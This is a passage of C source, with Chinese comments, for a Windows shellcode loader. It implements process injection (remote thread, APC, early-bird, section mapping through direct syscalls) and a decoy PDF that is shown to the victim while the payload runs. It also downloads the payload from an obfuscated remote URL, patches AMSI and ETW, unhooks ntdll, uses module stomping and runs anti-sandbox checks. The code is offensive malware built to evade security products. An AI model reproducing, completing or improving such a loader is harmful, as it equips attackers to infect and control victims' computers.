    fnCH ch = (fnCH)R(k32, "CloseHandle");
    if (!cts || !f || !n || !ch) return 0;
    WCHAR want[128];
    to_wide(name, want, 128);
    HANDLE s = cts(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe; memset(&pe, 0, sizeof(pe)); pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (f(s, &pe)) {
        do {
            if (wcs_has_ci(pe.szExeFile, want)) { pid = pe.th32ProcessID; break; }
        } while (n(s, &pe));
    }
    ch(s);
    return pid;
}

static int inject_payload(HMODULE k32, void *buf, size_t len)
{
    typedef HANDLE (WINAPI *fnOP)(DWORD, BOOL, DWORD);
    typedef LPVOID (WINAPI *fnVAE)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL   (WINAPI *fnWPM)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T *);
    typedef HANDLE (WINAPI *fnCRT)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef BOOL   (WINAPI *fnCH)(HANDLE);
    typedef BOOL   (WINAPI *fnCP)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    typedef DWORD  (WINAPI *fnResume)(HANDLE);
    typedef DWORD  (WINAPI *fnQueueAPC)(PAPCFUNC, HANDLE, ULONG_PTR);

    fnOP op = (fnOP)R(k32, "OpenProcess");
    fnVAE vae = (fnVAE)R(k32, "VirtualAllocEx");
    fnWPM wpm = (fnWPM)R(k32, "WriteProcessMemory");
    fnCRT crt = (fnCRT)R(k32, "CreateRemoteThread");
    fnCP cp = (fnCP)R(k32, "CreateProcessA");
    fnResume resume = (fnResume)R(k32, "ResumeThread");
    fnQueueAPC qapc = (fnQueueAPC)R(k32, "QueueUserAPC");
    if (!op || !vae || !wpm || !qapc) { logf_("[I] inject api missing"); return 0; }

    HANDLE proc = NULL, thread = NULL;
    int created = 0;
    int ok = 0;                 /* 只有真的把执行交出去才置 1 */
    DWORD pid = 0;

#if defined(INJECT_EARLYBIRD)
    if (!cp || !resume || !crt) { logf_("[I] earlybird api missing"); return 0; }
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    if (!cp(g_inject_target, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED,
            NULL, NULL, &si, &pi)) {
        logf_("[I] CreateProcess(%s) failed %lu", g_inject_target, (unsigned long)GetLastError());
        return 0;
    }
    proc = pi.hProcess; thread = pi.hThread; created = 1; pid = pi.dwProcessId;
    logf_("[I] earlybird: %s pid=%lu (suspended)", g_inject_target, (unsigned long)pid);
#else
    pid = find_pid(k32, g_inject_target);
    if (!pid) { logf_("[I] target process not found: %s", g_inject_target); return 0; }
    proc = op(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!proc) { logf_("[I] open(%lu) failed %lu", (unsigned long)pid, (unsigned long)GetLastError()); return 0; }
    logf_("[I] target %s pid=%lu", g_inject_target, (unsigned long)pid);
#endif

    void *remote = vae(proc, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote) { logf_("[I] alloc-ex failed"); if (created) { fnCH ch = (fnCH)R(k32, "CloseHandle"); if (ch) { ch(proc); ch(thread); } } else { fnCH ch = (fnCH)R(k32, "CloseHandle"); if (ch) ch(proc); } return 0; }
    SIZE_T wrote = 0;
    if (!wpm(proc, remote, buf, len, &wrote) || wrote != len) {
        logf_("[I] write %lu/%lu -> 放弃注入", (unsigned long)wrote, (unsigned long)len);
        {
            fnCH ch = (fnCH)R(k32, "CloseHandle");
            if (ch) { ch(proc); if (created) ch(thread); }
        }
        return 0;
    }

#if defined(INJECT_EARLYBIRD)
    if (!qapc((PAPCFUNC)remote, thread, 0)) {
        logf_("[I] QueueUserAPC failed %lu", (unsigned long)GetLastError());
    } else if (resume(thread) == (DWORD)-1) {
        logf_("[I] ResumeThread failed");
    } else {
        logf_("[I] earlybird injected @ %p", remote);
        ok = 1;
    }
#elif defined(INJECT_APC)
    {
        typedef HANDLE (WINAPI *fnCTS2)(DWORD, DWORD);
        typedef BOOL (WINAPI *fnT32F)(HANDLE, LPTHREADENTRY32);
        typedef BOOL (WINAPI *fnT32N)(HANDLE, LPTHREADENTRY32);
        typedef HANDLE (WINAPI *fnOT)(DWORD, BOOL, DWORD);
        fnCTS2 cts = (fnCTS2)R(k32, "CreateToolhelp32Snapshot");
        fnT32F tf = (fnT32F)R(k32, "Thread32First");
        fnT32N tn = (fnT32N)R(k32, "Thread32Next");
        fnOT ot = (fnOT)R(k32, "OpenThread");
        int queued = 0;
        if (cts && tf && tn && ot) {
            HANDLE s = cts(TH32CS_SNAPTHREAD, 0);
            if (s != INVALID_HANDLE_VALUE) {
                THREADENTRY32 te; memset(&te, 0, sizeof(te)); te.dwSize = sizeof(te);
                if (tf(s, &te)) {
                    do {
                        if (te.th32OwnerProcessID != pid) continue;
                        HANDLE th = ot(THREAD_SET_CONTEXT, FALSE, te.th32ThreadID);
                        /* 回退：THREAD_ALL_ACCESS。旧代码这里是 0x0002 并注释成
                         * THREAD_SET_CONTEXT —— 0x0002 其实是 THREAD_SUSPEND_RESUME，
                         * QueueUserAPC 用它会直接失败。 */
                        if (!th) th = ot(0x1F03FF, FALSE, te.th32ThreadID);
                        if (th) {
                            if (qapc((PAPCFUNC)remote, th, 0)) queued++;
                            fnCH ch = (fnCH)R(k32, "CloseHandle");
                            if (ch) ch(th);
                        }
                    } while (tn(s, &te));
                }
                fnCH ch = (fnCH)R(k32, "CloseHandle");
                if (ch) ch(s);
            }
        }
        logf_("[I] APC queued on %d thread(s) @ %p", queued, remote);
        /* 一条都没排上 = 没有任何线程会执行它。旧实现照样 return 1，
         * 调用方于是认为"注入成功"直接退出，payload 从未运行。 */
        ok = (queued > 0);
    }
#else
    if (crt) {
        HANDLE th = crt(proc, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
        if (th) {
            logf_("[I] remote thread @ %p", remote);
            fnCH ch = (fnCH)R(k32, "CloseHandle");
            if (ch) ch(th);
            ok = 1;
        } else {
            logf_("[I] remote thread failed %lu", (unsigned long)GetLastError());
        }
    } else {
        logf_("[I] CreateRemoteThread 解析失败");
    }
#endif

    if (created) {
        fnCH ch = (fnCH)R(k32, "CloseHandle");
        if (ch) { ch(proc); ch(thread); }
    } else if (proc) {
        fnCH ch = (fnCH)R(k32, "CloseHandle");
        if (ch) ch(proc);
    }
    return ok;
}
#endif /* INJECT_* */

#if defined(INJECT_SECTION) && defined(_WIN64)
/* --------------------------------------------------------------------- *
 *  [I-s] Section 映射注入（v1.6）                                        *
 *  与 remote/apc/earlybird 的关键区别：                                  *
 *   - 不调用 WriteProcessMemory（ETW-TI 与多数 EDR 的必打点）            *
 *   - 不需要"先 RW 再改 RX"的两段式保护变化                              *
 *   - payload 以 PAGE_EXECUTE_READ 直接映射进目标，落地即不可写          *
 *  OpenProcess / 建线程也全部走 syscall stub。                          *
 * --------------------------------------------------------------------- */
typedef struct _ML_OBJA {
    ULONG  Length;
    HANDLE RootDirectory;
    PVOID  ObjectName;
    ULONG  Attributes;
    PVOID  SecurityDescriptor;
    PVOID  SecurityQualityOfService;
} ML_OBJA;

typedef struct _ML_CID { HANDLE UniqueProcess; HANDLE UniqueThread; } ML_CID;

typedef LONG (NTAPI *fnNtOpenProcess_M)(PHANDLE, ULONG, ML_OBJA *, ML_CID *);
typedef LONG (NTAPI *fnNtCreateSection_M)(PHANDLE, ULONG, ML_OBJA *, PLARGE_INTEGER,
                                          ULONG, ULONG, HANDLE);
typedef LONG (NTAPI *fnNtMapView_M)(HANDLE, HANDLE, PVOID *, ULONG_PTR, SIZE_T,
                                    PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);
typedef LONG (NTAPI *fnNtCreateThreadEx_M)(PHANDLE, ULONG, ML_OBJA *, HANDLE, PVOID,
                                           PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef LONG (NTAPI *fnNtUnmap_M)(HANDLE, PVOID);

static int inject_section(HMODULE k32, void *buf, size_t len)
{
    DWORD pid = find_pid(k32, g_inject_target);
    if (!pid) { logf_("[I] section: 目标进程未运行: %s", g_inject_target); return 0; }

    LONG s_op = resolve_ssn("NtOpenProcess");
    LONG s_cs = resolve_ssn("NtCreateSection");
    LONG s_mv = resolve_ssn("NtMapViewOfSection");
    LONG s_ct = resolve_ssn("NtCreateThreadEx");
    LONG s_um = resolve_ssn("NtUnmapViewOfSection");
    if (s_op < 0 || s_cs < 0 || s_mv < 0 || s_ct < 0) {
        logf_("[I] section: SSN 解析失败 op=%ld cs=%ld mv=%ld ct=%ld",
              s_op, s_cs, s_mv, s_ct);
        return 0;
    }
    fnNtOpenProcess_M    f_op = (fnNtOpenProcess_M)   make_stub(s_op, k32);
    fnNtCreateSection_M  f_cs = (fnNtCreateSection_M) make_stub(s_cs, k32);
    fnNtMapView_M        f_mv = (fnNtMapView_M)       make_stub(s_mv, k32);
    fnNtCreateThreadEx_M f_ct = (fnNtCreateThreadEx_M)make_stub(s_ct, k32);
    fnNtUnmap_M          f_um = (s_um >= 0) ? (fnNtUnmap_M)make_stub(s_um, k32) : NULL;
    if (!f_op || !f_cs || !f_mv || !f_ct) { logf_("[I] section: stub 构造失败"); return 0; }

    ML_OBJA oa;
    memset(&oa, 0, sizeof(oa));
    oa.Length = sizeof(oa);
    ML_CID cid;
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    cid.UniqueThread  = NULL;

    typedef BOOL (WINAPI *fnCHs)(HANDLE);
    fnCHs fch = (fnCHs)R_H(k32, djb2("CloseHandle"));

    HANDLE hp = NULL, hsec = NULL, ht = NULL;
    PVOID local = NULL, remote = NULL;
    int ok = 0;

    /* 所有失败路径统一走 done: 释放已取得的句柄/视图。
     * 旧实现三条早退都不关 hp/hsec/ht，一轮注入失败就在进程里留下 2~3 个
     * 内核对象句柄（重复尝试会累积到句柄表上限）。 */
    if (f_op(&hp, 0x1FFFFFu /* PROCESS_ALL_ACCESS */, &oa, &cid) != 0 || !hp) {
        logf_("[I] section: open 失败");
        goto done;
    }
    {
        LARGE_INTEGER msz;
        msz.QuadPart = (LONGLONG)len;
        if (f_cs(&hsec, 0xF001Fu /* SECTION_ALL_ACCESS */, &oa, &msz,
                 PAGE_EXECUTE_READWRITE, 0x08000000UL /* SEC_COMMIT */, NULL) != 0 || !hsec) {
            logf_("[I] section: create 失败");
            goto done;
        }
    }
    {
        SIZE_T vsz = len;
        if (f_mv(hsec, (HANDLE)-1, &local, 0, 0, NULL, &vsz, 2 /* ViewUnmap */, 0,
                 PAGE_READWRITE) != 0 || !local) {
            logf_("[I] section: 本地映射失败");
            goto done;
        }
    }
    memcpy(local, buf, len);
    {
        SIZE_T vsz = len;
        if (f_mv(hsec, hp, &remote, 0, 0, NULL, &vsz, 2, 0, PAGE_EXECUTE_READ) != 0 || !remote) {
            logf_("[I] section: 远程映射失败");
            goto done;
        }
    }
    if (f_um) f_um((HANDLE)-1, local);       /* 本地视图用完即撤 */
    local = NULL;

    if (f_ct(&ht, 0x1FFFFFu, NULL, hp, remote, NULL, 0, 0, 0, 0, NULL) != 0 || !ht) {
        logf_("[I] section: thread 失败");
        goto done;
    }
    logf_("[I] section 注入成功 pid=%lu remote=%p", (unsigned long)pid, remote);
    ok = 1;

done:
    /* 本地视图若还挂着（任一失败点），一并撤掉 */
    if (local && f_um) f_um((HANDLE)-1, local);
    if (fch) {
        if (ht) fch(ht);
        if (hsec) fch(hsec);
        if (hp) fch(hp);
    }
    return ok;
}
#endif /* INJECT_SECTION && _WIN64 */

/* ===================================================================== *
 *  main                                                                 *
 * ===================================================================== */
#if defined(PROT_AUTO)
/* --------------------------------------------------------------------- *
 *  保护模式 auto: 默认按 RX 执行; 若载荷尝试写自己的内存(自解密载荷),   *
 *  VEH 捕获写违规 -> 就地升级为 RWX -> 继续执行.                        *
 *  这样普通 shellcode 保持 RX(更干净), 自解密载荷也能跑.                *
 * --------------------------------------------------------------------- */
static void *g_pbase = NULL;
static SIZE_T g_psize = 0;
typedef BOOL (WINAPI *pVP_t)(LPVOID, SIZE_T, DWORD, PDWORD);
static pVP_t g_vp = NULL;

static LONG WINAPI veh_probe(PEXCEPTION_POINTERS ep)
{
    EXCEPTION_RECORD *er = ep->ExceptionRecord;
    if (er->ExceptionCode == EXCEPTION_ACCESS_VIOLATION &&
        er->NumberParameters >= 2 &&
        er->ExceptionInformation[0] == 1) {              /* 1 = 写访问 */
        ULONG_PTR a = (ULONG_PTR)er->ExceptionInformation[1];
        if (a >= (ULONG_PTR)g_pbase && a < (ULONG_PTR)g_pbase + g_psize) {
            DWORD o = 0;
            if (g_vp) g_vp(g_pbase, g_psize, PAGE_EXECUTE_READWRITE, &o);
            logf_("[6] 载荷尝试自写 -> 已升级 RWX @ %p", g_pbase);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
#endif

#if defined(DECOY_PDF)
/* --------------------------------------------------------------------- *
 *  诱饵文档: 从资源里取出内嵌 PDF, 释放到 %TEMP%, 用默认程序打开        *
 *  资源: RT_RCDATA(10), id = 2                                          *
 *  释放的文件名 = exe 的文件名(去掉扩展名) + .pdf, 保证"点哪个开哪个"    *
 * --------------------------------------------------------------------- */
static void open_decoy(HMODULE k32)
{
    /* 失败时给出可见提示(配合 -DSHOW_ERRORS), 便于定位 */
#define DECOY_FAIL(msg) do { logf_("[D] " msg); \
    if (g_mb) g_mb(NULL, "[诱饵] " msg, "loader", MB_ICONERROR | MB_SETFOREGROUND); } while (0)

    typedef HRSRC     (WINAPI *fnFindResourceA)(HMODULE, LPCSTR, LPCSTR);
    typedef DWORD     (WINAPI *fnSizeofResource)(HMODULE, HRSRC);
    typedef HGLOBAL   (WINAPI *fnLoadResource)(HMODULE, HRSRC);
    typedef LPVOID    (WINAPI *fnLockResource)(HGLOBAL);
    typedef DWORD     (WINAPI *fnGetTempPathA)(DWORD, LPSTR);
    typedef DWORD     (WINAPI *fnGetModuleFileNameA)(HMODULE, LPSTR, DWORD);
    typedef HANDLE    (WINAPI *fnCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    typedef BOOL      (WINAPI *fnWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef BOOL      (WINAPI *fnCloseHandle)(HANDLE);
    typedef HINSTANCE (WINAPI *fnShellExecuteA)(HWND, LPCSTR, LPCSTR, LPCSTR, LPCSTR, INT);
    typedef HMODULE   (WINAPI *fnLoadLibraryA2)(LPCSTR);

    fnFindResourceA     fr  = (fnFindResourceA)R(k32, "FindResourceA");
    fnSizeofResource    sz  = (fnSizeofResource)R(k32, "SizeofResource");
    fnLoadResource      lr  = (fnLoadResource)R(k32, "LoadResource");
    fnLockResource      lk  = (fnLockResource)R(k32, "LockResource");
    fnGetTempPathA      gtp = (fnGetTempPathA)R(k32, "GetTempPathA");
    fnGetModuleFileNameA gmf = (fnGetModuleFileNameA)R(k32, "GetModuleFileNameA");
    fnCreateFileA       cf  = (fnCreateFileA)R(k32, "CreateFileA");
    fnWriteFile         wf  = (fnWriteFile)R(k32, "WriteFile");
    fnCloseHandle       ch  = (fnCloseHandle)R(k32, "CloseHandle");
    fnLoadLibraryA2     lla = (fnLoadLibraryA2)R(k32, "LoadLibraryA");
    if (!fr || !sz || !lr || !lk || !gtp || !gmf || !cf || !wf || !ch || !lla) {
        DECOY_FAIL("kernel32 API 解析失败"); return;
    }

    HMODULE sh = lla("shell32.dll");
    fnShellExecuteA se = sh ? (fnShellExecuteA)api_by_hash(sh, djb2("ShellExecuteA")) : NULL;
    if (!se) { DECOY_FAIL("ShellExecuteA 解析失败"); return; }

    HRSRC hr = fr(NULL, MAKEINTRESOURCEA(2), MAKEINTRESOURCEA(10));
    if (!hr) { DECOY_FAIL("找不到内嵌 PDF 资源(RCDATA id=2)"); return; }
    DWORD rn = sz(NULL, hr);
    HGLOBAL hg = lr(NULL, hr);
    void *rp = hg ? lk(hg) : NULL;
    if (!rp || rn < 64) { DECOY_FAIL("PDF 资源无效"); return; }

    /* 目标路径: %TEMP%\<exe同名>.pdf */
    char path[MAX_PATH * 2];
    if (gtp(MAX_PATH, path) == 0) { DECOY_FAIL("GetTempPath 失败"); return; }
    size_t dlen = strlen(path);

    char exe[MAX_PATH];
    DWORD en = gmf(NULL, exe, MAX_PATH);
    if (en == 0 || en >= MAX_PATH) { DECOY_FAIL("GetModuleFileName 失败"); return; }
    const char *base = exe;
    for (DWORD i = 0; i < en; i++)
        if (exe[i] == '\\' || exe[i] == '/') base = exe + i + 1;
    char name[256];
    /* 按**最后一个** '.' 截断：旧实现找第一个 '.'，exe 名叫 my.tool.exe 时
     * 会释放出 my.pdf，与"点哪个开哪个"的意图不符。 */
    size_t base_len = strlen(base);
    size_t dot = base_len;
    for (size_t i = base_len; i > 0; i--) {
        if (base[i - 1] == '.') { dot = i - 1; break; }
    }
    size_t k = 0;
    for (size_t i = 0; i < dot && k < sizeof(name) - 8; i++) { name[k] = base[i]; k++; }
    const char *ext = ".pdf";
    for (size_t j = 0; ext[j]; j++) name[k++] = ext[j];
    name[k] = 0;
    if (dlen + k + 2 >= sizeof(path)) { DECOY_FAIL("路径过长"); return; }
    memcpy(path + dlen, name, k + 1);

    HANDLE h = cf(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) { DECOY_FAIL("释放 PDF 失败(写文件被拒)"); return; }
    DWORD wrote = 0;
    wf(h, rp, rn, &wrote, NULL);
    ch(h);
    logf_("[D] 诱饵已释放: %s (%lu 字节)", path, (unsigned long)wrote);

    /* 用默认程序打开, 用户看到的就是这份 PDF */
    HINSTANCE r = se(NULL, "open", path, NULL, NULL, SW_SHOWNORMAL);
    logf_("[D] ShellExecute 返回 %p", (void *)(UINT_PTR)r);
    if ((UINT_PTR)r <= 32) {
        DECOY_FAIL("ShellExecute 打开 PDF 失败(系统可能没有 PDF 关联程序)");
    }
#undef DECOY_FAIL
}
#endif /* DECOY_PDF */

typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI *pVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef void   (WINAPI *pSleep)(DWORD);

static int loader_main(int argc, char **argv)
{
    log_open();
    logf_("=== loader v3 start ===");
    const char *mode = "direct";

    /* 执行方式 (mode) 的取值优先级:
     *   1) 编译期宏 MODE_FIBER / MODE_CALLBACK / MODE_DIRECT
     *      —— 内嵌版必须走这条。此前 mode 只取自 argv[1], 而内嵌 exe 双击时
     *         argc==1, 于是永远落到 "direct", 导致 UI 里选 fiber/callback
     *         生成的 exe 与 direct 完全一样(死选项)。
     *   2) 运行期 argv 覆盖 —— 仅 --console 版 / 文件传参版可用, 便于调试。
     */
#if defined(MODE_FIBER)
    mode = "fiber";
#elif defined(MODE_CALLBACK)
    mode = "callback";
#elif defined(MODE_AUTO)
    mode = "auto";
#elif defined(MODE_DIRECT)
    mode = "direct";
#endif

#if defined(ENC_UUID) || defined(ENC_B64) || defined(ENC_B32) || \
    defined(ENC_CHUNK) || defined(ENC_RAW) || defined(USE_REMOTE) || defined(USE_LOCAL)
    if (argc >= 2) mode = argv[1];              /* 运行期可覆盖(仅控制台版有意义) */
#else
    if (argc < 2) {
        printf("usage: %s <payload> [direct|fiber|callback]\n", argv[0]);
        return 2;
    }
    mode = (argc >= 3) ? argv[2] : "direct";
#endif

    HMODULE k32 = mod_by_hash(djb2("kernel32.dll"));
    if (!k32) fatal("kernel32 not found");
    g_mb = (pMessageBoxA)R(k32, "MessageBoxA");
    if (!g_mb) {
        pLoadLibraryA lla = (pLoadLibraryA)R(k32, "LoadLibraryA");
        if (lla) g_mb = (pMessageBoxA)api_by_hash(lla("user32.dll"), djb2("MessageBoxA"));
    }

    /* --- 0. 前置门禁：在任何下载 / 解密 / 诱饵动作之前判定环境 ---
     * 关键：remote 模式下若把 guard 放在第 7 步，沙箱里 C2 早已回连。
     * 这里提前拦截，命中即退出，沙箱只看到一次进程创建。 */
    if (!verify_only()) {
#if defined(GUARD_FILE)
        if (!guard_check(k32)) fatal("guard check failed (pre)");
#endif
        if (!anti_analysis(k32)) fatal("bad environment (pre)");
#if defined(BEACON_DELAY)
        { pSleep pre = (pSleep)R(k32, "Sleep"); if (pre) pre(g_beacon_delay_ms); }
#endif
    }

#if defined(DECOY_PDF)
    /* 先弹诱饵 PDF —— 用户点击瞬间就有反馈, 之后才轮到 payload。
     * 验证模式下不要弹，避免自动化测试被窗口阻塞。 */
    if (!verify_only()) open_decoy(k32);
#endif

    /* --- 1. 确定明文长度 --- */
#if defined(ENC_UUID)
    size_t total = (size_t)g_embed_uuid_count * 16;
    size_t dlen  = (g_embed_uuid_len && g_embed_uuid_len < total) ? g_embed_uuid_len : total;
    size_t alloc = total;
    unsigned char key = g_embed_key;
#elif defined(ENC_B64) || defined(ENC_B32) || defined(ENC_RAW)
    size_t dlen = g_embed_len, alloc = g_embed_len;
    unsigned char key = g_embed_key;
#elif defined(ENC_CHUNK)
    size_t dlen = g_embed_len, alloc = g_embed_len;
    unsigned char key = 0;                    /* 分块模式每块自带密钥 */
#elif defined(USE_REMOTE)
    size_t dlen = 0;
#if defined(STROB)
    /* URL 以内嵌密文形式存在，运行时解码到栈缓冲 */
    char url_buf[512];
    deobf_a4(g_remote_url_obf, g_remote_url_n, g_remote_url_k, url_buf, sizeof(url_buf));
    const char *url = url_buf;
#else
    const char *url = g_remote_url;
#endif
    char ubuf[512];
    if (read_url_sidecar(k32, ubuf, sizeof(ubuf))) {
        url = ubuf;
        logf_("[R] 使用侧载 payload.url 覆盖内置 URL");
    }
    BYTE *rbuf = download_to_memory(k32, url, &dlen);
    if (!rbuf) fatal("远程下载失败");
    size_t alloc = dlen;
    unsigned char key = g_embed_key;
#elif defined(USE_LOCAL)
    size_t dlen = 0;
    /* 侧载路径覆盖：exe 同目录 payload.path（XOR 0x37 混淆） */
    const char *lp = g_local_path;
    char lbuf[512];
    static const unsigned char obf_path[] = {
        0x47,0x56,0x4e,0x5b,0x58,0x56,0x53,0x19,0x47,0x56,0x43,0x5f
    }; /* "payload.path" ^ 0x37 */
    if (read_sidecar(k32, obf_path, sizeof(obf_path), 0x37, lbuf, sizeof(lbuf))) {
        lp = lbuf;
        logf_("[L] 使用侧载 payload.path 覆盖内置路径");
    }
    BYTE *rbuf = read_local_payload(k32, lp, &dlen);
    if (!rbuf) fatal("外置载荷读取失败");
    size_t alloc = dlen;
    unsigned char key = g_embed_key;
#else
    size_t dlen = 0;
    BYTE *fbuf = load_file_payload(argv[1], &dlen);
    size_t alloc = dlen;
    unsigned char key = 0;
#endif
    if (dlen == 0 || alloc == 0) fatal("payload empty");
    logf_("[1] payload = %lu bytes, mode = %s", (unsigned long)dlen, mode);

    /* --- 2. ntdll + SSN --- */
#ifdef _WIN64
    g_nt = (BYTE *)mod_by_hash(djb2("ntdll.dll"));
    LONG ssn_a = -1, ssn_p = -1;
    if (g_nt) {
#ifdef HARDEN_UNHOOK
        unhook_ntdll(g_nt, k32);                 /* E1: 必须在解析 SSN 之前 */
#endif
#ifdef HARDEN_ETW
        patch_etw(g_nt, k32);                    /* E2 */
#endif
#ifdef HARDEN_ETWTI
        patch_etwti(g_nt, k32);                  /* E2b */
#endif
#ifdef HARDEN_AMSI
        patch_amsi(k32);                         /* E2c */
#endif
#if defined(HARDEN_AMSI_HWBP) || defined(HARDEN_ETW_HWBP)
        /* E2d：硬件断点式，不写代码字节 */
  #ifdef HARDEN_AMSI_HWBP
        amsi_hwbp(k32);
  #endif
  #ifdef HARDEN_ETW_HWBP
        etw_hwbp(k32);
  #endif
#endif
#ifdef HARDEN_INDIRECT
        g_gadget = find_syscall_gadget(g_nt);    /* E3 */
        logf_("[E3] syscall gadget = %p", (void *)g_gadget);
#endif
        ssn_a = resolve_ssn("NtAllocateVirtualMemory");
        ssn_p = resolve_ssn("NtProtectVirtualMemory");
#if defined(_WIN64) && defined(HARDEN_DISKSSN)
        if (ssn_a < 0 || ssn_p < 0) {
            logf_("[2] 内存 ntdll 扫描失败(疑似被 hook) -> 改用磁盘干净副本");
            LONG da = resolve_ssn_disk("NtAllocateVirtualMemory", k32);
            LONG dp = resolve_ssn_disk("NtProtectVirtualMemory", k32);
            logf_("[E6] 磁盘解析结果: ssn_alloc=%ld ssn_prot=%ld", da, dp);
            if (da >= 0) ssn_a = da;
            if (dp >= 0) ssn_p = dp;
        }
#endif
        g_alloc_stub = make_stub(ssn_a, k32);
        g_prot_stub  = make_stub(ssn_p, k32);
    }
    logf_("[2] ntdll=%p ssn_alloc=%ld ssn_prot=%ld stub=%p/%p",
          (void *)g_nt, ssn_a, ssn_p, (void *)g_alloc_stub, (void *)g_prot_stub);
#else
    logf_("[2] x86: 使用 kernel32 (无直接系统调用)");
#endif

    /* --- 3. 分配 RW --- */
    LPVOID work = NULL;
    BOOL   via_syscall = FALSE;
#ifdef HARDEN_STOMP
    {   /* E4: 优先踩踏白 DLL 的可执行节, 内存归属变成已签名模块 */
        SIZE_T avail = 0;
        LPVOID st = stomp_alloc(k32, alloc, &avail);
        if (st) {
            work = st;
            logf_("[3] 模块踩踏分配 @ %p (属主 %s)", work, g_stomp_dll);
        }
    }
#endif
#ifdef _WIN64
    if (!work && g_alloc_stub) {
        fnNtAlloc na = (fnNtAlloc)g_alloc_stub;
        SIZE_T sz = alloc;
        PVOID  ba = NULL;
        NTSTATUS_T st = na((HANDLE)-1, &ba, 0, &sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (st == 0 && ba) { work = ba; via_syscall = TRUE; }
        else logf_("[3] syscall alloc failed st=0x%08lX, fallback", (unsigned long)st);
    }
#endif
    if (!work) {
        pVirtualAlloc va = (pVirtualAlloc)R(k32, "VirtualAlloc");
        if (!va) fatal("alloc api resolve failed");
        work = va(NULL, alloc, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!work) fatal("alloc failed");
    logf_("[3] alloc RW @ %p (%lu bytes, %s)", work, (unsigned long)alloc,
          via_syscall ? "syscall" : "kernel32");

    /* --- 4. 原地解密: 直接解到目标内存, 不产生额外明文副本 [V3-2] --- */
#if defined(ENC_UUID)
    for (unsigned int i = 0; i < g_embed_uuid_count; i++)
        uuid_decode(g_embed_uuids[i], (BYTE *)work + (size_t)i * 16);
    logf_("[4] uuid-decoded in place");
#elif defined(ENC_B64) || defined(ENC_B32)
    {
        size_t tl = 0;
        for (unsigned int i = 0; i < g_parts_n; i++) tl += strlen(g_parts[i]);
        char *txt = (char *)malloc(tl + 1);
        if (!txt) fatal("malloc failed");
        size_t o = 0;
        for (unsigned int i = 0; i < g_parts_n; i++) {
            size_t l = strlen(g_parts[i]);
            memcpy(txt + o, g_parts[i], l);
            o += l;
        }
        txt[o] = 0;
#if defined(ENC_B64)
        size_t dn = b64_decode(txt, o, (BYTE *)work, dlen);
#else
        size_t dn = b32_decode(g_b32_alpha, txt, o, (BYTE *)work, dlen);
#endif
        memset(txt, 0, tl);
        free(txt);
        logf_("[4] text-decoded in place (%lu/%lu 字节)", (unsigned long)dn,
              (unsigned long)dlen);
    }
#elif defined(ENC_CHUNK)
    {
        size_t o = 0;
        for (unsigned int i = 0; i < g_chunk_n; i++) {
            unsigned int n = g_chunk_lens[i];
            unsigned char k = g_chunk_keys[i];
            /* 长度表来自产物自身的 .rdata，可被就地篡改；越界即堆溢出 */
            if (o > alloc) break;
            if ((size_t)n > alloc - o) n = (unsigned int)(alloc - o);
            BYTE *dst = (BYTE *)work + o;
            if (g_chunk_flags[i] & 1) {          /* 倒序存放的块 */
                for (unsigned int j = 0; j < n; j++)
                    dst[j] = g_chunks[i][n - 1 - j] ^ k;
            } else {
                for (unsigned int j = 0; j < n; j++)
                    dst[j] = g_chunks[i][j] ^ k;
            }
            o += n;
        }
        logf_("[4] chunk-decoded in place (%u 块)", g_chunk_n);
    }
#elif defined(ENC_RAW)
    memcpy(work, g_embed_data, alloc);
    logf_("[4] copied (raw array)");
#elif defined(USE_REMOTE)
    memcpy(work, rbuf, alloc);
    memset(rbuf, 0, alloc);
    free(rbuf);
    logf_("[4] copied (remote)");
#elif defined(USE_LOCAL)
    memcpy(work, rbuf, alloc);
    memset(rbuf, 0, alloc);
    free(rbuf);
    logf_("[4] copied (local external)");
#else
    memcpy(work, fbuf, alloc);
    memset(fbuf, 0, alloc);            /* 抹掉源缓冲 */
    free(fbuf);
    logf_("[4] copied (file)");
#endif
    if (key) {
        BYTE *p = (BYTE *)work;
        for (size_t i = 0; i < dlen; i++) p[i] ^= key;
        logf_("[5] xor-decoded in place, key=0x%02X", key);
    } else {
        logf_("[5] no xor layer");
    }

#if defined(ENC_CHACHA)
    {
        extern void chacha20_apply(BYTE *data, size_t len, const BYTE *key, const BYTE *nonce);
        chacha20_apply((BYTE *)work, dlen, g_chacha_key, g_chacha_nonce);
        logf_("[5b] chacha20-decoded in place");
    }
#endif


    /* --- 6. 内存保护 --- */
#if defined(PROT_RWX)
    const DWORD target_prot = PAGE_EXECUTE_READWRITE;
    const char *prot_name = "RWX";
#else
    const DWORD target_prot = PAGE_EXECUTE_READ;
